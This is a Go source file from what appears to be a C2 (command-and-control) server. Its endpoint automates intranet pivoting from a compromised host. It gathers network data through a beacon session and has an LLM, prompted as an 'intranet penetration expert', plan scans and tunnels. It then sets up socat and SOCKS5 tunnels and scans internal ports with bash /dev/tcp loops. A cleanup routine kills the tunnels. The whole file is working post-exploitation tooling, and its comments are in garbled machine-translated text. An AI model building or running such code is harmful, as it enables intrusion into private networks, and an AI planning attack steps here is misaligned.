package server

// c2_tunnel_ai.go — AI onekeyintranet穿透：
//   POST /api/tools/c2/tunnel/auto     onekey穿透（AI driverfullautomatic）
//   POST /api/tools/c2/tunnel/stop     onekeystopped（alreadyhave，increasestrongclean）
//
// AI onekeyprocess：
//   1) informationcollect：from beacon getintranet IP segment、routebytable、ARP table
//   2) AI analysis：LLM judgmentwhichsomenetsegmentvalueget穿透、whichsomeintranetservicehavepricevalue
//   3) automaticestablishtunnel：SOCKS5 + targetend socat（automaticselectport）
//   4) verifyconnectpassability：passpassedtunnelprobeintranetservice
//   5) result汇report：穿透了whichsomenetsegment、discovery了whichsomeservice

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"os/exec"
	"strings"
	"time"
)

// ---- AI onekey穿透 ----

// c2TunnelAutoPrompt AI analysisintranetinformationandplanning穿透。
const c2TunnelAutoPrompt = `youisintranetpenetration专家。rootaccording totargetmachineofnetworkinformation，planningintranet穿透strategy。

input：targetmachineofnetworkinterface、routebytable、ARP tableinformation。
output：strictof JSON countgroup，each元素isoneitem穿透movedo：
[
  {"action":"tunnel","reason":"iswhatneed穿透thiscountnetsegment"},
  {"action":"scan","target":"needscanofintranet IP ornetsegment","ports":"portcolumntable","reason":"iswhatscan"},
  {"action":"probe","target":"IP:port","reason":"iswhatneedprobethiscountservice"}
]

rulethen：
1. mostmultiple 5 itemmovedo（保守execution）
2. tunnel movedomostmultiple 1 item（buildoneitem SOCKS tunnelthen够）
3. excellentfirstscantargetmachineplacein /24 netsegmentofusuallyseeport（22,80,443,3306,5432,6379,8080,8443）
4. such asresultdiscoverynewofexistlivehost，probethatopenservice
5. outputonlycontain JSON，notneed围bar、notneedexplain

onlyoutput JSON。`

// C2TunnelAction AI planningof穿透movedo。
type C2TunnelAction struct {
	Action string `json:"action"` // tunnel / scan / probe
	Target string `json:"target"`
	Ports  string `json:"ports"`
	Reason string `json:"reason"`
}

// TunnelAutoResult onekey穿透result。
type TunnelAutoResult struct {
	Step   string `json:"step"`
	Detail string `json:"detail"`
	Output string `json:"output"`
	OK     bool   `json:"ok"`
}

// POST /api/tools/c2/tunnel/auto — AI onekey穿透。
func (s *Server) c2TunnelAuto(w http.ResponseWriter, r *http.Request) {
	var b struct {
		SessionID  string `json:"session_id"`
		Hostname   string `json:"hostname"`
		InternalIP string `json:"internal_ip"`
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil || b.SessionID == "" {
		writeErr(w, 400, "session_id required")
		return
	}

	results := []TunnelAutoResult{}

	// th 1 step：informationcollect（networkinterface+routeby+ARP）
	networkInfo, err := s.c2ExecAndWait(r, b.SessionID,
		"ip -4 addr show | grep 'inet ' | grep -v '127.0.0.1'; echo '---'; ip route | head -10; echo '---'; cat /proc/net/arp 2>/dev/null | head -10")
	if err != nil {
		writeErr(w, 502, "informationcollectfailed: "+err.Error())
		return
	}
	results = append(results, TunnelAutoResult{Step: "informationcollect", Detail: "networkinterface/routeby/ARP", Output: truncateStr(networkInfo, 500), OK: true})

	// th 2 step：AI analysisplanning
	profileID := s.reviewerProfileID()
	if profileID == 0 {
		if p, err := s.m.pg.ActiveProfile(); err == nil && p != nil {
			profileID = p.ID
		}
	}
	prov, _, ok := s.providerForProfile(profileID)
	if !ok {
		writeErr(w, 502, "LLM notcanuse")
		return
	}
	ctx, cancel := context.WithTimeout(context.Background(), 60*time.Second)
	defer cancel()
	prompt := fmt.Sprintf("targethost %s (%s) ofnetworkinformation：\n%s\n\npleaseplanningintranet穿透strategy：", b.Hostname, b.InternalIP, truncateStr(networkInfo, 2000))
	aiRaw, err := streamCollectText(ctx, prov, c2TunnelAutoPrompt, prompt)
	if err != nil {
		results = append(results, TunnelAutoResult{Step: "AI analysis", Detail: err.Error(), OK: false})
		writeJSON(w, 200, map[string]any{"data": results})
		return
	}

	// 剥code围bar
	aiRaw = strings.TrimSpace(aiRaw)
	if i := strings.Index(aiRaw, "["); i >= 0 {
		if j := strings.LastIndex(aiRaw, "]"); j > i {
			aiRaw = aiRaw[i : j+1]
		}
	}
	var actions []C2TunnelAction
	if err := json.Unmarshal([]byte(aiRaw), &actions); err != nil || len(actions) == 0 {
		results = append(results, TunnelAutoResult{Step: "AI analysis", Detail: "AI outputparsefailed（cancanisanalysisabilitybackanswer）", Output: truncateStr(aiRaw, 500), OK: false})
		writeJSON(w, 200, map[string]any{"data": results})
		return
	}
	results = append(results, TunnelAutoResult{Step: "AI analysis", Detail: fmt.Sprintf("planning %d itemmovedo", len(actions)), OK: true})

	// th 3 step：executionmovedo
	for _, act := range actions {
		switch act.Action {
		case "tunnel":
			// establishtunnel
			remotePort := 13400 + len(tunnelState.Tunnels)*10
			if err := s.c2TunnelDeploy(r, b.SessionID, b.Hostname, b.InternalIP, remotePort, nil); err != nil {
				results = append(results, TunnelAutoResult{Step: "establishtunnel", Detail: err.Error(), OK: false})
				continue
			}
			if !tunnelState.SocksRunning {
				if err := s.c2SocksStart(11080); err != nil {
					results = append(results, TunnelAutoResult{Step: "SOCKS5", Detail: fmt.Sprintf("target socat :%d alreadydeploy，SOCKS5: %s", remotePort, err.Error()), OK: true})
					continue
				}
			}
			results = append(results, TunnelAutoResult{
				Step: "establishtunnel", OK: true,
				Detail: fmt.Sprintf("SOCKS5 :%d + target socat :%d alreadyestablish", tunnelState.SocksPort, remotePort),
			})
			s.c2Audit(b.SessionID, b.Hostname, "tunnel_auto", "AI auto tunnel")

		case "scan":
			// intranetscan（bytargetmachineisskipboard）
			ports := act.Ports
			if ports == "" {
				ports = "22,80,443,3306,5432,6379,8080,8443"
			}
			cmd := fmt.Sprintf(`bash -c 'for p in %s; do (echo >/dev/tcp/%s/$p) 2>/dev/null && echo "OPEN %s:$p"; done; echo SCAN-DONE'`, ports, act.Target, act.Target)
			out, err := s.c2ExecAndWait(r, b.SessionID, cmd)
			if err != nil {
				results = append(results, TunnelAutoResult{Step: "intranetscan " + act.Target, Detail: err.Error(), OK: false})
				continue
			}
			open := strings.Count(out, "OPEN")
			results = append(results, TunnelAutoResult{
				Step: "intranetscan " + act.Target, OK: true,
				Detail: fmt.Sprintf("discovery %d countopenport", open),
				Output: truncateStr(out, 300),
			})

		case "probe":
			// probeservice
			parts := strings.SplitN(act.Target, ":", 2)
			if len(parts) != 2 {
				continue
			}
			cmd := fmt.Sprintf(`bash -c '(echo >/dev/tcp/%s/%s) 2>/dev/null && echo "ALIVE %s" || echo "DEAD %s"'`, parts[0], parts[1], act.Target, act.Target)
			out, err := s.c2ExecAndWait(r, b.SessionID, cmd)
			if err != nil {
				continue
			}
			alive := strings.Contains(out, "ALIVE")
			results = append(results, TunnelAutoResult{
				Step: "probe " + act.Target, OK: alive,
				Detail: map[bool]string{true: "serviceexistlive", false: "notcanreach"}[alive],
			})
		}
	}

	// summary
	tunnelState.mu.Lock()
	tunnelCount := len(tunnelState.Tunnels)
	socksPort := tunnelState.SocksPort
	socksRunning := tunnelState.SocksRunning
	tunnelState.mu.Unlock()

	summary := fmt.Sprintf("完成：SOCKS5 %s（:%d），%d 条隧道。浏览器连 socks5://127.0.0.1:%d i.e.can穿透intranet。",
		map[bool]string{true: "running", false: "notstart"}[socksRunning], socksPort, tunnelCount, socksPort)
	if socksRunning {
		results = append(results, TunnelAutoResult{Step: "complete", Detail: summary, OK: true})
	}

	writeJSON(w, 200, map[string]any{"data": results})
}

// POST /api/tools/c2/tunnel/stop（increasestrongversion：clearall socat/gost + statusreturnzero）
func (s *Server) c2TunnelStopEnhanced(w http.ResponseWriter, r *http.Request) {
	// 杀targetend socat
	for _, t := range tunnelState.Tunnels {
		if t.Status == "active" {
			_, _ = s.c2ExecAndWait(r, t.SessionID, fmt.Sprintf("pkill -f 'TCP-LISTEN:%d' 2>/dev/null; echo OK", t.RemotePort))
			s.c2Audit(t.SessionID, t.Hostname, "tunnel_stop", "")
		}
	}
	// 杀platformend
	c2SocksStop()
	tunnelState.Tunnels = nil
	// foreheadoutsideclean残keep socat
	_ = execCommand("pkill", "-f", "socat.*TCP-LISTEN:13")
	writeJSON(w, 200, map[string]any{"ok": true, "message": "tunnelalreadyallstoppedandclean"})
}

// execCommand 简singlepackageinstall。
func execCommand(name string, args ...string) error {
	cmd := exec.Command(name, args...)
	return cmd.Run()
}
